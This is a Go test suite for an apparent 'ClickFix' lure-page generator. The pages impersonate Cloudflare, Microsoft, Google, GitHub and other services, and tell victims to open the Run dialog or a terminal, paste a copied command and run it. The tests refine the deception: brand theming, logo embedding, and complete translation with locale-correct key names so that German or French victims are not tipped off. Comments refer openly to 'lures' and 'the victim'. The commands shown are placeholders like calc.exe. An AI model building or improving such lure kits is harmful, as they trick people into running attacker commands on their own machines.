		"webp":      {[]byte("RIFF\x00\x00\x00\x00WEBPVP8 "), "image/webp", true},
		"svg":       {[]byte(`<svg xmlns="http://www.w3.org/2000/svg"/>`), "image/svg+xml", true},
		"svg+xml":   {[]byte("<?xml version=\"1.0\"?>\n<svg/>"), "image/svg+xml", true},
		"svg+bom":   {append([]byte{0xef, 0xbb, 0xbf}, []byte("<svg/>")...), "image/svg+xml", true},
		"html":      {[]byte("<html><body>no</body></html>"), "", false},
		"text":      {[]byte("just text"), "", false},
		"empty":     {nil, "", false},
		"pe":        {[]byte("MZ\x90\x00"), "", false},
		"zip/ooxml": {[]byte("PK\x03\x04"), "", false},
	}
	for name, c := range cases {
		mime, ok := sniffImage(c.in)
		if ok != c.ok || mime != c.mime {
			t.Errorf("%s: sniffImage = (%q,%v), want (%q,%v)", name, mime, ok, c.mime, c.ok)
		}
	}
}

// The built-in themes must stay asset-free; only an explicit upload may embed one.
func TestThemesStayAssetFreeButUploadsAreAllowed(t *testing.T) {
	for _, k := range ThemeKeys() {
		b, _ := ClickFix(ClickFixOptions{Command: "c", Brand: k})
		if strings.Contains(string(b), "data:image") {
			t.Errorf("brand %q embeds a raster asset without an upload", k)
		}
	}
	b, err := ClickFix(ClickFixOptions{Command: "c", LogoImage: pngBytes()})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(b), "data:image") {
		t.Error("an explicit upload should be embedded")
	}
}

func TestLogoRestGapsAreStated(t *testing.T) {
	joined := strings.ToLower(strings.Join(LogoRestGaps(), " "))
	for _, must := range []string{"signature", "trademark", "magic bytes", "<img>", "kib"} {
		if !strings.Contains(joined, must) {
			t.Errorf("the logo honesty surface does not mention %q", must)
		}
	}
}

func max(a, b int) int {
	if a > b {
		return a
	}
	return b
}

// luminance is a rough perceived brightness of a #rrggbb colour, used only by the
// palette sanity test.
func luminance(hex string) int {
	if len(hex) != 7 || hex[0] != '#' {
		return 0
	}
	v := [3]int{}
	for i := 0; i < 3; i++ {
		n := 0
		for _, c := range hex[1+2*i : 3+2*i] {
			n *= 16
			switch {
			case c >= '0' && c <= '9':
				n += int(c - '0')
			case c >= 'a' && c <= 'f':
				n += int(c-'a') + 10
			case c >= 'A' && c <= 'F':
				n += int(c-'A') + 10
			}
		}
		v[i] = n
	}
	return (v[0]*299 + v[1]*587 + v[2]*114) / 1000
}

// ── localisation ─────────────────────────────────────────────────────────────

func TestEveryLocaleIsComplete(t *testing.T) {
	for _, code := range LocaleKeys() {
		l := locales[code]
		if l.Code != code {
			t.Errorf("locale %q: Code field says %q", code, l.Code)
		}
		fields := map[string]string{
			"Name": l.Name, "Eng": l.Eng,
			"StepWinOpen": l.StepWinOpen, "StepWinPaste": l.StepWinPaste,
			"StepMacOpen": l.StepMacOpen, "StepMacPaste": l.StepMacPaste,
			"StepLinOpen": l.StepLinOpen, "StepLinPaste": l.StepLinPaste,
			"StepDone": l.StepDone,
			"Title":    l.Title, "Heading": l.Heading, "Note": l.Note,
			"CheckLbl": l.CheckLbl, "Button": l.Button, "Footer": l.Footer,
			"Copied": l.Copied, "Verifying": l.Verifying, "Verified": l.Verified,
		}
		for name, v := range fields {
			if strings.TrimSpace(v) == "" {
				t.Errorf("locale %q: %s is empty", code, name)
			}
		}
		// The progress handler walks MSGS in step with the bar; a short list leaves
		// the status line blank for the rest of the animation.
		if len(l.StatusMsgs) != 4 {
			t.Errorf("locale %q: %d status messages, want 4", code, len(l.StatusMsgs))
		}
	}
	if len(locales) < 8 {
		t.Errorf("only %d languages; the feature promises German, English and more", len(locales))
	}
}

// English must stay exactly what the 1:1 port produced: no localisation scaffolding
// in the document at all.
func TestEnglishIsUnchangedAndScaffoldFree(t *testing.T) {
	for _, lang := range []string{"", "en", "EN"} {
		b, err := ClickFix(ClickFixOptions{Command: "calc.exe", Brand: BrandCloudflare, Lang: lang})
		if err != nil {
			t.Fatal(err)
		}
		s := string(b)
		for _, forbidden := range []string{"data-l10n", "navigator.languages", "window.__L="} {
			if strings.Contains(s, forbidden) {
				t.Errorf("lang=%q leaked localisation scaffolding: %q", lang, forbidden)
			}
		}
		for _, want := range []string{`<html lang="en">`, "Windows + R", "Ctrl + V", ">Copied<", "Just a moment"} {
			if !strings.Contains(s, want) {
				t.Errorf("lang=%q lost the original English %q", lang, want)
			}
		}
	}
}

// A fixed language must replace the chrome COMPLETELY — a page with German steps and
// an English heading is worse than no localisation at all.
func TestFixedLanguageLeavesNoEnglishChrome(t *testing.T) {
	leftovers := []string{
		"Windows + R</strong> to open", "Ctrl + V</strong> to paste", "will complete <strong>automatically",
		">Copied<", ">Copied!<", "Verifying\\u2026", "'Verifying", "Verify you are human",
		"Just a moment", "Security verification", "Checking connection",
	}
	for _, code := range LocaleKeys() {
		if code == "en" {
			continue
		}
		for _, brand := range ThemeKeys() {
			b, err := ClickFix(ClickFixOptions{Command: "calc.exe", Brand: brand, Lang: code})
			if err != nil {
				t.Fatalf("%s/%s: %v", code, brand, err)
			}
			s := string(b)
			for _, bad := range leftovers {
				if strings.Contains(s, bad) {
					t.Errorf("%s/%s still contains English chrome %q", code, brand, bad)
				}
			}
			if !strings.Contains(s, `<html lang="`+code+`">`) {
				t.Errorf("%s/%s did not set the html lang attribute", code, brand)
			}
			// A fixed language is deterministic: no dictionary, no language script.
			if strings.Contains(s, "navigator.languages") || strings.Contains(s, "data-l10n") {
				t.Errorf("%s/%s emitted auto-mode scaffolding for a fixed language", code, brand)
			}
		}
	}
}

// The point of the feature: the modifier-key names are LOCALE-correct, not translated
// prose around English key names.
func TestModifierKeyNamesAreLocaleCorrect(t *testing.T) {
	cases := map[string]struct{ want, reject []string }{
		"de": {want: []string{"Strg + V", "Strg + Umschalt + V", "Ausführen"}, reject: []string{"Ctrl + V", "Ctrl + Shift"}},
		"fr": {want: []string{"Ctrl + Maj + V", "Entrée", "Exécuter"}, reject: []string{"Ctrl + Shift + V"}},
		"es": {want: []string{"Ctrl + Mayús + V", "Intro", "Ejecutar"}, reject: []string{"Ctrl + Shift + V"}},
		"it": {want: []string{"Ctrl + Maiusc + V", "Invio", "Esegui"}, reject: []string{"Ctrl + Shift + V"}},
		"pl": {want: []string{"Uruchom", "Enter"}, reject: []string{"Run dialog"}},
		"nl": {want: []string{"Uitvoeren", "Enter"}, reject: []string{"Run dialog"}},
		"pt": {want: []string{"Executar", "Enter"}, reject: []string{"Run dialog"}},
	}
	for code, c := range cases {
		win, _ := ClickFix(ClickFixOptions{Command: "x", Lang: code, OS: "windows"})
		lin, _ := ClickFix(ClickFixOptions{Command: "x", Lang: code, OS: "linux"})
		both := string(win) + string(lin)
		for _, w := range c.want {
			if !strings.Contains(both, w) {
				t.Errorf("%s: missing locale key name %q", code, w)
			}
		}
		for _, r := range c.reject {
			if strings.Contains(both, r) {
				t.Errorf("%s: kept the English key name %q", code, r)
			}
		}
	}
}

func TestLocalisedStepsPerOS(t *testing.T) {
	for _, code := range LocaleKeys() {
		for _, os := range []string{"windows", "macos", "linux"} {
			b, err := ClickFix(ClickFixOptions{Command: "x", Lang: code, OS: os})
			if err != nil {
				t.Fatal(err)
			}
			s := string(b)
			if n := strings.Count(s, `class="step"`); n != 3 {
				t.Errorf("%s/%s: %d steps, want 3", code, os, n)
			}
			if os == "macos" && !strings.Contains(s, "&#8984;") {
				t.Errorf("%s/macos: no command symbol in the steps", code)
			}
			if os == "windows" && !strings.Contains(s, "Windows + R") {
				t.Errorf("%s/windows: the Win+R shortcut is not a translatable string", code)
			}
		}
	}
}

func TestNormLangAndLocaleFor(t *testing.T) {
	cases := map[string]string{
		"de": "de", "DE": "de", "de-AT": "de", "de_DE": "de", "pt-BR": "pt",
		" fr ": "fr", "auto": "auto", "AUTO": "auto", "": "", "klingon": "klingon",
	}
	for in, want := range cases {
		if got := normLang(in); got != want {
			t.Errorf("normLang(%q) = %q, want %q", in, got, want)
		}
	}
	// Anything we do not carry resolves to English rather than erroring: a lure that
	// fails to build helps nobody, and English is the honest fallback.
	for _, in := range []string{"", "auto", "klingon", "zz-ZZ"} {
		if LocaleFor(in).Code != "en" {
			t.Errorf("LocaleFor(%q) should fall back to English, got %q", in, LocaleFor(in).Code)
		}
	}
	if LocaleFor("de-CH").Code != "de" {
		t.Error("a regional tag should resolve to its base language")
	}
}

func TestAutoModeCarriesEveryLanguage(t *testing.T) {
	b, err := ClickFix(ClickFixOptions{Command: "calc.exe", Brand: BrandMicrosoft, Lang: "auto", OS: "windows"})
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	// English stays in the markup — the fallback for a language we do not carry.
	if !strings.Contains(s, `<html lang="en">`) {
		t.Error("auto mode should render English markup")
	}
	if !strings.Contains(s, "navigator.languages") {
		t.Error("auto mode has no runtime language selection")
	}
	for _, slot := range l10nSlots {
		if !strings.Contains(s, `data-l10n="`+slot+`"`) {
			t.Errorf("auto mode has no hook for the %q slot", slot)
		}
	}
	// Every non-English language must be in the dictionary, keyed by its code.
	for _, code := range LocaleKeys() {
		if code == "en" {
			continue
		}
		if !strings.Contains(s, `"`+code+`":{`) {
			t.Errorf("auto mode dictionary is missing %q", code)
		}
	}
	if strings.Contains(s, `"en":{`) {
		t.Error("the dictionary carries English, which is already the markup")
	}
	// The wrappers must not disturb layout.
	if n := strings.Count(s, "display:contents"); n != len(l10nSlots) {
		t.Errorf("%d layout-neutral wrappers, want %d", n, len(l10nSlots))
	}
}

// An operator's own wording is not a translatable string: it must survive into every
// language, which means it must be ABSENT from the dictionary.
func TestOperatorOverridesAreNotTranslated(t *testing.T) {
	o := ClickFixOptions{
		Command: "calc.exe", Brand: BrandCloudflare, Lang: "auto",
		Heading: "Acme IT — Gerätefreigabe", ButtonLabel: "Freigeben",
		Title: "Acme IT", Note: "Interner Hinweis", Footer: "Acme IT Services",
	}
	b, err := ClickFix(o)
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	for _, want := range []string{"Acme IT — Gerätefreigabe", "Freigeben", "Interner Hinweis", "Acme IT Services"} {
		if !strings.Contains(s, want) {
			t.Errorf("the operator's %q is missing from the page", want)
		}
	}
	dict, err := autoDict(o)
	if err != nil {
		t.Fatal(err)
	}
	for _, slot := range []string{`"heading"`, `"button"`, `"title"`, `"subtext"`, `"footer"`} {
		if strings.Contains(dict, slot) {
			t.Errorf("the dictionary would overwrite the operator's %s", slot)
		}
	}
	// The slots the operator did NOT set must still be translated.
	if !strings.Contains(dict, `"steps"`) || !strings.Contains(dict, `"copied"`) {
		t.Error("the dictionary dropped the slots the operator left alone")
	}

	// Without overrides every slot is present.
	full, err := autoDict(ClickFixOptions{Command: "calc.exe", Brand: BrandCloudflare, Lang: "auto"})
	if err != nil {
		t.Fatal(err)
	}
	for _, slot := range []string{`"heading"`, `"button"`, `"title"`, `"subtext"`, `"footer"`, `"steps"`, `"msgs"`} {
		if !strings.Contains(full, slot) {
			t.Errorf("an unoverridden build is missing the %s slot", slot)
		}
	}
}

func TestOperatorOverrideWinsInFixedLanguage(t *testing.T) {
	b, err := ClickFix(ClickFixOptions{Command: "x", Brand: BrandGitHub, Lang: "de",
		Heading: "Acme Heading", ButtonLabel: "Acme Button"})
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	if !strings.Contains(s, "Acme Heading") || !strings.Contains(s, "Acme Button") {
		t.Error("the operator's wording lost to the translation")
	}
	if strings.Contains(s, "Kontoüberprüfung erforderlich</span></h2>") {
		t.Error("the German heading overwrote the operator's")
	}
}

func TestBadgeTextKeepsPerBrandPunctuation(t *testing.T) {
	// Microsoft's and Google's ported templates exclaim; the others do not.
	for brand, wantBang := range map[Brand]bool{
		BrandMicrosoft: true, BrandGoogle: true,
		BrandCloudflare: false, BrandGitHub: false, BrandAkamai: false,
		BrandFastly: false, BrandGeneric: false, BrandCustom: false,
	} {
		en := badgeText(ThemeFor(brand), LocaleFor("en"))
		de := badgeText(ThemeFor(brand), LocaleFor("de"))
		if wantBang {
			if en != "Copied!" || de != "Kopiert!" {
				t.Errorf("%s: badge = %q/%q, want Copied!/Kopiert!", brand, en, de)
			}
		} else if en != "Copied" || de != "Kopiert" {
			t.Errorf("%s: badge = %q/%q, want Copied/Kopiert", brand, en, de)
		}
	}
}

// The verifying/verified button states live in the behaviour JS; they must come from
// the locale, or a German page says "Verifying…" at the one moment the victim is
// watching the button.
func TestButtonStatesAreLocalised(t *testing.T) {
	b, err := ClickFix(ClickFixOptions{Command: "x", Brand: BrandAkamai, Lang: "de"})
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	if !strings.Contains(s, "Wird überprüft") || !strings.Contains(s, "Bestätigt") {
		t.Error("the button states were not localised")
	}
	if strings.Contains(s, "Verifying") || strings.Contains(s, "'Verified") {
		t.Error("an English button state survived into a German build")
	}
}

// LocaleCoverage is the honesty surface for the translations — it must report what
// brandCopy actually contains, not a hopeful summary.
func TestLocaleCoverageMatchesReality(t *testing.T) {
	cov := LocaleCoverage()
	if len(cov) != len(locales)-1 {
		t.Errorf("coverage lists %d languages, %d are localisable", len(cov), len(locales)-1)
	}
	for code, brands := range cov {
		for _, b := range brands {
			if _, ok := brandCopy[Brand(b)][code]; !ok {
				t.Errorf("coverage claims brand copy for %s/%s that does not exist", b, code)
			}
		}
	}
	// What the docs and the designer promise: Cloudflare everywhere, German for most.
	for code := range cov {
		found := false
		for _, b := range cov[code] {
			if b == string(BrandCloudflare) {
				found = true
			}
		}
		if !found {
			t.Errorf("Cloudflare has no authored copy in %q, but the designer says it does", code)
		}
	}
	if len(cov["de"]) < 6 {
		t.Errorf("German covers only %d brands; the feature was built for German", len(cov["de"]))
	}
	// Every language referenced by brandCopy must exist.
	for brand, byLang := range brandCopy {
		if ThemeFor(brand).Key != brand {
			t.Errorf("brandCopy has an entry for the unknown brand %q", brand)
		}
		for code := range byLang {
			if _, ok := locales[code]; !ok {
				t.Errorf("brandCopy[%s] has an entry for the unsupported language %q", brand, code)
			}
			if code == "en" {
				t.Errorf("brandCopy[%s] overrides English, which must stay the 1:1 port", brand)
			}
		}
	}
}

// A brand without authored copy falls back to the language's generic vocabulary —
// never to English.
func TestUnauthoredBrandFallsBackToGenericNotEnglish(t *testing.T) {
	// Fastly has German copy but not Polish.
	if _, ok := brandCopy[BrandFastly]["pl"]; ok {
		t.Skip("fixture assumption changed: Fastly now has Polish copy")
	}
	th := ThemeFor(BrandFastly).localise(LocaleFor("pl"))
	if th.Heading != locales["pl"].Heading {
		t.Errorf("fallback heading = %q, want the Polish generic %q", th.Heading, locales["pl"].Heading)
	}
	if th.Heading == ThemeFor(BrandFastly).Heading {
		t.Error("the fallback kept the English heading")
	}
}

func TestAutoDictIsDeterministic(t *testing.T) {
	o := ClickFixOptions{Command: "calc.exe", Brand: BrandGoogle, Lang: "auto", OS: "macos"}
	a, err := autoDict(o)
	if err != nil {
		t.Fatal(err)
	}
	b, err := autoDict(o)
	if err != nil {
		t.Fatal(err)
	}
	if a != b {
		t.Error("the dictionary is not reproducible between builds")
	}
	var parsed map[string]map[string]interface{}
	if err := json.Unmarshal([]byte(a), &parsed); err != nil {
		t.Fatalf("the dictionary is not valid JSON: %v", err)
	}
	if len(parsed) != len(locales)-1 {
		t.Errorf("%d languages in the dictionary, want %d", len(parsed), len(locales)-1)
	}
	for code, e := range parsed {
		msgs, ok := e["msgs"].([]interface{})
		if !ok || len(msgs) != 4 {
			t.Errorf("%s: status messages did not survive into the dictionary", code)
		}
	}
}

func TestLanguagesCatalogue(t *testing.T) {
	langs := Languages()
	if len(langs) != len(locales)+1 { // every language except English, plus "" and "auto"
		t.Errorf("catalogue lists %d entries, want %d", len(langs), len(locales)+1)
	}
	if langs[0].Key != "" {
		t.Error("English must be the first (default) entry")
	}
	if langs[len(langs)-1].Key != langAuto {
		t.Error("auto should be offered last")
	}
	for _, l := range langs {
		if l.Label == "" || l.Note == "" {
			t.Errorf("catalogue entry %q has no label or note", l.Key)
		}
	}
}

func TestLocaleRestGapsAreStated(t *testing.T) {
	joined := strings.ToLower(strings.Join(LocaleRestGaps(), " "))
	for _, must := range []string{"keyboard layout", "navigator.languages", "javascript",
		"signature", "not translated", "rtl", "generic"} {
		if !strings.Contains(joined, must) {
			t.Errorf("the localisation honesty surface does not mention %q", must)
		}
	}
}
